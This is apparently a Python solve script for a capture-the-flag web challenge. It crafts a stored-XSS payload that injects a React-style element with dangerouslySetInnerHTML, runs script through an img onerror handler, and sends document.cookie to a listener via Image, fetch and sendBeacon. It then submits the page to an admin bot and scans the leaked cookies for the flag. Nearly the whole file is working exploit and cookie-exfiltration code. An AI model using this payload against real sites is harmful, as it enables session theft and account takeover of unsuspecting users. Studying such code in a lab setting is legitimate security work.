import json
import os
import re
import socket
import sys
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler
from socketserver import TCPServer

FLAG_RE = re.compile(r"x3c\{[^}]+\}")
XSS_MARK = "X3C_MARK"

captured_leaks = []
leak_lock = threading.Lock()


class LeakHandler(BaseHTTPRequestHandler):
    def _record(self):
        with leak_lock:
            captured_leaks.append(self.path)
        body = b"ok"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        try:
            self.wfile.write(body)
        except Exception:
            pass

    def do_GET(self):
        self._record()

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        if length:
            try:
                self.rfile.read(length)
            except Exception:
                pass
        self._record()

    def log_message(self, *args):
        return


def start_listener():
    server = TCPServer(("127.0.0.1", 0), LeakHandler)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, server.server_address[1]


def challenge_dir():
    env = os.environ.get("CTF_CHALLENGE_DIR")
    if env:
        return env
    return os.getcwd()


def target_url():
    for key in ("CTF_TARGET_URL", "TARGET_URL"):
        value = os.environ.get(key)
        if value:
            return value.rstrip("/")
    host = os.environ.get("CTF_HOST") or "127.0.0.1"
    port = os.environ.get("CTF_PORT") or "36409"
    return "http://%s:%s" % (host, port)


def bot_host():
    return os.environ.get("CTF_BOT_HOST") or os.environ.get("BOT_HOST") or "127.0.0.1"


def bot_port():
    raw = os.environ.get("CTF_BOT_PORT") or os.environ.get("BOT_PORT") or "34901"
    try:
        return int(raw)
    except ValueError:
        return 34901


def build_payload(exfil_base):
    js = (
        "window.__xss=1;"
        "console.log('" + XSS_MARK + "',document.cookie);"
        "(function(){"
        "var c=document.cookie;"
        "var u='" + exfil_base + "/leak?c='+encodeURIComponent(c);"
        "try{(new Image()).src=u;}catch(e){}"
        "try{fetch(u,{mode:'no-cors'}).catch(function(){});}catch(e){}"
        "try{navigator.sendBeacon(u);}catch(e){}"
        "})();"
    )
    html = "<img src=x onerror=\"" + js + "\">"
    injected = {
        "__b": 1,
        "type": "span",
        "props": {"dangerouslySetInnerHTML": {"__html": html}},
    }
    data = {
        "title": "Tier",
        "rows": [
            {"rank": injected, "items": ["x"]},
        ],
    }
    return urllib.parse.quote(json.dumps(data, separators=(",", ":")), safe="")


def send_to_bot(url, host, port, wait_seconds):
    sock = socket.create_connection((host, port), timeout=10)
    try:
        sock.sendall((url + "\n").encode("utf-8"))
    except Exception:
        pass
    sock.settimeout(1.0)
    buf = b""
    start = time.time()
    silent_after = None
    while time.time() - start < wait_seconds:
        try:
            chunk = sock.recv(65536)
            if not chunk:
                break
            buf += chunk
            silent_after = None
        except socket.timeout:
            silent_after = time.time()
            if silent_after - start > wait_seconds - 0.5:
                break
        except Exception:
            break
    try:
        sock.close()
    except Exception:
        pass
    return buf.decode("utf-8", "replace")


def strip_ansi(text):
    return re.sub(r"\x1b\[[0-9;]*m", "", text)


def main():
    base_challenge = challenge_dir()
    target = target_url()
    _ = base_challenge

    server, port = start_listener()
    exfil_base = "http://127.0.0.1:%d" % port

    encoded_data = build_payload(exfil_base)
    submit_url = "http://127.0.0.1/?data=" + encoded_data

    host = bot_host()
    bport = bot_port()

    output = send_to_bot(submit_url, host, bport, 14.0)

    time.sleep(1.0)
    with leak_lock:
        leaks = list(captured_leaks)

    server.shutdown()
    try:
        server.server_close()
    except Exception:
        pass

    combined = strip_ansi(output)
    combined_leaks = "\n".join(urllib.parse.unquote(l) for l in leaks)
    haystack = combined + "\n" + combined_leaks

    flags = FLAG_RE.findall(haystack)
    print(output)
    if flags:
        flag = flags[0]
        print(flag)
        return 0
    return 0


if __name__ == "__main__":
    sys.exit(main())
